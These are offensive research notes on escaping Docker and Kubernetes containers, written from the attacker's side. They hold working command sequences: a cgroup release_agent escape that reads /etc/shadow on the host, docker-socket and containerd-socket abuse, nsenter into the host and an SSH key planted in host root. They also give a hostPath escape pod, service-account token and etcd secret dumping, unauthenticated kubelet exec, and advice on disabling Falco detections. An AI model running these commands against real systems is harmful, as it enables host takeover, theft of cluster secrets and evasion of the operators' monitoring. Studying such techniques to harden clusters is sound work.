# Container Escape Techniques — Research Notes

Techniques for escaping container isolation. Organized from Docker-level primitives
through Kubernetes-specific attack paths. Assumes attacker has code execution
inside a container and wants to reach the host or the cluster control plane.

---

## Container Isolation Primitives (What We Are Breaking)

Linux containers are not VMs. There is no hypervisor boundary. Isolation comes from:

1. **Namespaces** — Limit visibility: pid, net, mnt, uts, ipc, user namespaces
2. **Cgroups** — Limit resources: CPU, memory, block I/O
3. **Capabilities** — Fine-grained privilege: CAP_NET_ADMIN, CAP_SYS_ADMIN, etc.
4. **Seccomp** — Syscall filtering (Docker default profile blocks ~40 dangerous syscalls)
5. **AppArmor / SELinux** — MAC policies on file access, process behavior

Escape techniques work by abusing one or more of these. Privileged containers
remove most of these restrictions by design.

---

## Privileged Container Escape

### Via /proc/sysrq-trigger

The sysrq interface exposes kernel functionality through a virtual file.
In a privileged container, the host's /proc is accessible.

```bash
# Check if we are in a privileged container
cat /proc/self/status | grep CapEff
# If CapEff is ffffffffffffffff, we have all capabilities

# Mount the host filesystem
mkdir /tmp/host
mount /dev/sda1 /tmp/host  # or whichever block device

# Escape via chroot
chroot /tmp/host /bin/bash

# Or drop SSH key into host root
mkdir -p /tmp/host/root/.ssh
cat /attacker-key.pub >> /tmp/host/root/.ssh/authorized_keys
```

The sysrq-trigger write path:

```bash
# Write to sysrq trigger to crash/reboot host (destructive, for testing)
echo b > /proc/sysrq-trigger  # reboot

# More useful: check proc for host process visibility
ls /proc/1/  # In privileged container, this is the host's PID 1
cat /proc/1/environ  # Host init environment variables
```

### Via cgroup notify_on_release

This is the classic Felix Wilhelm technique (2019). Works in privileged containers
because they share the host's cgroup namespace.

```bash
# Create a new cgroup
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x

# Allow cgroup to notify on release
echo 1 > /tmp/cgrp/x/notify_on_release

# Find the cgroup mount path on the host
host_path=$(sed -n 's/.*\sperdir=\([^,]*\).*/\1/p' /etc/mtab)

# Set the release_agent to a script we control
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Write the payload script
cat > /cmd << 'SCRIPT'
#!/bin/sh
ps aux > /output
cat /etc/shadow > /output2
SCRIPT
chmod +x /cmd

# Trigger the release agent by running a process in the cgroup and killing it
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs; sleep 0.1" &
sleep 0.2

# The release_agent ran as root on the HOST
cat /output
```

This works because `release_agent` runs with the cgroup namespace of the host.
When a cgroup becomes empty (all PIDs leave), the agent fires — in the host context.

---

## Docker Socket Mount Exploitation

The Docker socket at `/var/run/docker.sock` is the API endpoint for the Docker daemon.
The daemon runs as root. If the socket is mounted into a container, you have root on the host.

```bash
# Check if socket is present
ls -la /var/run/docker.sock

# Run a new container with the host filesystem mounted
docker run -v /:/host --rm -it ubuntu:22.04 chroot /host /bin/bash

# Or use docker exec to run directly on the host
# First, find a running container with a suitable image
docker ps
docker exec -it <container_id> nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

`nsenter` enters the namespaces of PID 1 (the host's init process),
effectively giving a shell with host namespaces.

Automated: deepce.sh (Docker Enumeration, Escalation of Privileges and Container Escapes)
automates detection and exploitation of this and other Docker misconfigs.

---

## Kernel Exploit Paths

### CVE-2019-5736: runc Overwrite

**Summary**: runc, the OCI container runtime used by Docker and Kubernetes, had a
vulnerability where an attacker with code execution in a container could overwrite
the runc binary on the host.

**Mechanism**:
```
1. runc executes processes by calling /proc/self/exe (the runc binary itself)
   to re-enter the container for exec operations (docker exec)
2. Inside the container, /proc/self/exe is a symlink to the runc binary on the host
3. An attacker can open /proc/self/exe for writing (via a race condition)
   because the file descriptor is in the container's namespace
4. The host's runc binary gets overwritten with attacker-controlled code
5. Next time runc is called (docker exec, next container start), host-level RCE
```

**Affected**: runc < 1.0-rc6, Docker < 18.09.2, Kubernetes with affected runc
**CVSS**: 7.2 (High)
**Patch**: runc now uses a sealed copy of itself via memfd_create

Proof of concept requires timing precision — the overwrite must happen while
runc holds the file descriptor open but before it execs. The window is narrow
but reliably exploitable with retry loops.

### CVE-2022-0185: Linux Kernel Heap Overflow in Filesystem Context

**Summary**: A heap overflow in the Linux kernel's `legacy_parse_param` function
(filesystems/fs_context.c) when processing filesystem mount options.

**Impact for containers**: An unprivileged user with CAP_SYS_ADMIN inside a
user namespace (which many container setups provide) could exploit this to
escape to the host.

```
Trigger path:
  - User namespace with CAP_SYS_ADMIN (enabled in many k8s deployments)
  - Call fsopen() + fsconfig() with long parameter values
  - Overflow heap metadata
  - Exploit to get kernel code execution -> disable namespace checks -> host escape
```

**Why it matters**: This is a class of bug (user namespace + kernel vuln) that
has recurred multiple times. User namespaces are required for rootless containers
but significantly expand the kernel attack surface for unprivileged users.

Related: CVE-2022-0492 (cgroup v1 escape), CVE-2021-22555 (Netfilter heap overflow)

---

## Namespace Escape Techniques

### PID Namespace Escape via /proc

If the container has a PID namespace but the host /proc is accessible:

```bash
# Check if host /proc is mounted
ls /proc/1/ns/

# If we can see host processes, we may be able to nsenter
# into a privileged host process using its namespace file descriptors
nsenter -t 1 -m -u -i -n -p -- bash
```

### User Namespace Abuse

User namespaces allow a process to have root inside the namespace while
being unprivileged outside. This is what enables rootless Docker.

Attack surface:
- User namespaces enable capabilities that allow syscalls that invoke
  kernel code paths not normally reachable by unprivileged users
- Many kernel vulns require capabilities but not necessarily root;
  user namespaces grant those capabilities "safely" — except when the kernel
  code handling them has bugs

The fix from kernel 6.x: restricting user namespace creation to processes
that already have CAP_SYS_ADMIN (defeating the point for unprivileged containers).
Distribution policies vary significantly.

---

## Capabilities Abuse

### CAP_SYS_ADMIN

This capability is described as "perform a range of system administration operations."
In practice it is close to root. With CAP_SYS_ADMIN:

```bash
# Mount arbitrary filesystems
mount -t cgroup2 none /tmp/cg2

# Use the cgroup release_agent escape above
# Load kernel modules
insmod /path/to/rootkit.ko

# Access /dev/mem (if not blocked by other mechanisms)
# Exploit kernel interfaces not available to regular processes
```

Docker does not give containers CAP_SYS_ADMIN by default.
Kubernetes pods requesting it in securityContext are extremely high risk.

### CAP_NET_ADMIN

Allows manipulation of the network stack:

```bash
# Modify routing tables to intercept traffic
ip route add default via <gateway> table <new-table>

# Inject raw packets
# Potentially intercept service mesh traffic (mTLS bypass if keys accessible)
# ARP spoofing against co-located containers on the same bridge
```

More relevant in multi-tenant Kubernetes where containers share network namespaces
or are on the same CNI bridge network.

### CAP_DAC_READ_SEARCH

Bypasses DAC (Discretionary Access Control) for read and search:

```bash
# shocker.c exploit: open files on host by file handle
# If we know a file's inode number, we can open it regardless of path permissions
# open_by_handle_at() syscall with correct mount_id + handle
```

The "Shocker" exploit from 2014 demonstrated reading /etc/shadow from outside
the container's filesystem namespace using this capability.

---

## Kubernetes-Specific Escape Paths

### hostPath Volume Mounts

Pod spec that mounts the host root filesystem:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: host-escape
spec:
  volumes:
  - name: host-vol
    hostPath:
      path: /
  containers:
  - name: escape
    image: ubuntu
    volumeMounts:
    - name: host-vol
      mountPath: /host
    command: ["bash", "-c", "chroot /host /bin/bash"]
```

This is the most direct path. If you can create pods with hostPath mounts,
you have full host filesystem access.

More subtle: mount only `/etc` or `/var/run/secrets` to avoid obvious red flags.

### Service Account Token Abuse

Every pod gets a service account token mounted at:
```
/var/run/secrets/kubernetes.io/serviceaccount/token
```

Default service accounts have limited permissions, but many apps are
deployed with overpermissioned service accounts.

```bash
# Get the token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# Query the API server
curl --cacert $CACERT \
     -H "Authorization: Bearer $TOKEN" \
     $APISERVER/api/v1/namespaces/kube-system/secrets

# If service account can create pods
curl --cacert $CACERT \
     -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/json" \
     -X POST \
     $APISERVER/api/v1/namespaces/default/pods \
     -d @privileged-pod.json
```

RBAC misconfigs enabling pod creation + hostPath = node compromise.
Common in CI/CD systems where build pods need to create test pods.

### etcd Access

etcd stores all Kubernetes cluster state including secrets and service account tokens.
If accessible (default port 2379), it contains everything:

```bash
# etcdctl without auth (misconfigured cluster)
ETCDCTL_API=3 etcdctl \
  --endpoints=https://etcd-host:2379 \
  get /registry/secrets --prefix

# The output is base64-encoded secrets including service account tokens,
# TLS certificates, and ConfigMap values that often contain credentials
```

etcd should only be accessible from the API server. Exposed etcd = complete
cluster compromise. Shockingly common in self-managed clusters.

### API Server Misconfiguration

Anonymous authentication enabled (--anonymous-auth=true) with loose RBAC:

```bash
# Check if anonymous access is possible
curl https://k8s-api:6443/api/v1/namespaces --insecure

# If the cluster has system:anonymous bound to cluster-admin (yes, this exists in the wild)
kubectl --server=https://k8s-api:6443 --insecure-skip-tls-verify \
        get secrets --all-namespaces
```

kubelet API (port 10250) unauthenticated — also seen in older clusters:

```bash
# List pods on node
curl -sk https://node-ip:10250/pods

# Execute command in pod via kubelet API
curl -sk https://node-ip:10250/exec/namespace/pod/container \
     -d "command=id&command=whoami&input=1&output=1&tty=1"
```

### Container Runtime Socket in Pods

If containerd socket is mounted instead of Docker socket:

```bash
# containerd socket
ls /run/containerd/containerd.sock

# Use ctr (containerd CLI)
ctr --address /run/containerd/containerd.sock containers list
ctr --address /run/containerd/containerd.sock run \
    --privileged \
    --mount type=bind,src=/,dst=/host,options=rbind:rw \
    docker.io/library/ubuntu:22.04 escape-container \
    chroot /host bash
```

---

## Detection Bypasses and OPSEC

Common container security tools that defenders use:
- **Falco**: syscall-level auditing. Rules fire on socket mounts, nsenter, /proc writes
- **Sysdig**: similar, more commercial
- **OPA/Gatekeeper**: Policy enforcement at API admission — catches spec-level misconfigs
- **kube-bench**: Checks CIS Kubernetes Benchmark compliance (static, not runtime)

Low-noise escape considerations:
- The cgroup release_agent technique generates unusual cgroup syscalls that Falco may catch
- nsenter shows up in audit logs as ptrace-class operations
- Creating privileged pods via the API generates an admission event

If you have write access to the Falco rules config (via overpermissioned service account
or hostPath to /etc/falco), you can disable specific detections before executing.

---

## References

- Felix Wilhelm, "Container Escape" — Google Project Zero blog
- Trail of Bits, "Understanding Docker container escapes"
- CVE-2019-5736 original write-up by dragonsector team
- CVE-2022-0185 write-up by Billy (theori.io)
- "Bad Pods" taxonomy — Ryan Emmons (github.com/BishopFox/badPods)
- deepce.sh container enumeration tool
- Kubernetes security documentation: Pod Security Admission
